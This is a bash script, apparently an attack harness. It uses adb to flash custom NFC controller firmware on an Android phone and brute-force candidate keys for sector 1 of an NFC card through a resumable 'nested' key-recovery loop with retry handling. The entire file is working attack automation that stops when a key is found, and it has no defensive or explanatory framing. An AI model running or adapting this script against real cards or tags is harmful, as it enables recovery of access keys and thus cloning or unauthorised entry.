#!/bin/bash
# Resumable sector-1 nested candidate test.
# usage: attack_loop.sh [batch] [total]
K=/data/local/tmp/sector1_candidates.txt
P=/data/local/tmp/attack_progress.txt
BATCH=${1:-1000}; TOTAL=${2:-61627}
OUTDIR="$(cd "$(dirname "$0")" && pwd)/attack_logs"; mkdir -p "$OUTDIR"
SKIP="$OUTDIR/skipped.txt"; : > "$SKIP"
idx=$(adb shell "cat $P 2>/dev/null" | tr -d '\r'); idx=${idx:-0}
echo "start idx=$idx batch=$BATCH total=$TOTAL"
retries=0
while [ "$idx" -lt "$TOTAL" ]; do
  adb shell 'kill -9 $(pidof nci_batch) 2>/dev/null; sleep 1; /data/local/tmp/nfc_write_fw_s10 /data/local/tmp/s10_app.bin >/dev/null 2>&1'
  timeout 400 adb shell "/data/local/tmp/nci_batch $K $idx $BATCH $P 0 0 1 3000 120 0 0 0 0" > "$OUTDIR/b_${idx}.log" 2>&1
  if grep -q "^FOUND" "$OUTDIR/b_${idx}.log"; then
    echo "FOUND:"; grep -E "^FOUND|^READ4" "$OUTDIR/b_${idx}.log"; exit 0
  fi
  grep -o "session fail at idx [0-9]*" "$OUTDIR/b_${idx}.log" | awk '{print $5}' >> "$SKIP"
  new=$(adb shell "cat $P 2>/dev/null" | tr -d '\r'); new=${new:-$idx}
  echo "batch start=$idx progress=$new"
  if [ "$new" -le "$idx" ]; then
    retries=$((retries+1)); adb shell 'kill -9 $(pidof nci_batch) 2>/dev/null'
    if [ "$retries" -ge 5 ]; then echo "no progress after 5 retries at $idx"; break; fi
  else retries=0; idx=$new; fi
done
echo "main pass end idx=$idx; retrying skipped candidates"
sort -n -u "$SKIP" -o "$SKIP"
while read -r s; do
  [ -z "$s" ] && continue
  adb shell 'kill -9 $(pidof nci_batch) 2>/dev/null; /data/local/tmp/nfc_write_fw_s10 /data/local/tmp/s10_app.bin >/dev/null 2>&1'
  timeout 120 adb shell "/data/local/tmp/nci_batch $K $s 1 $P 0 0 1 3000 120 0 0 0 0" > "$OUTDIR/r_${s}.log" 2>&1
  if grep -q "^FOUND" "$OUTDIR/r_${s}.log"; then echo "FOUND (retry):"; grep -E "^FOUND|^READ4" "$OUTDIR/r_${s}.log"; exit 0; fi
done < "$SKIP"
echo "attack finished, no key found; tested to $idx plus skips"
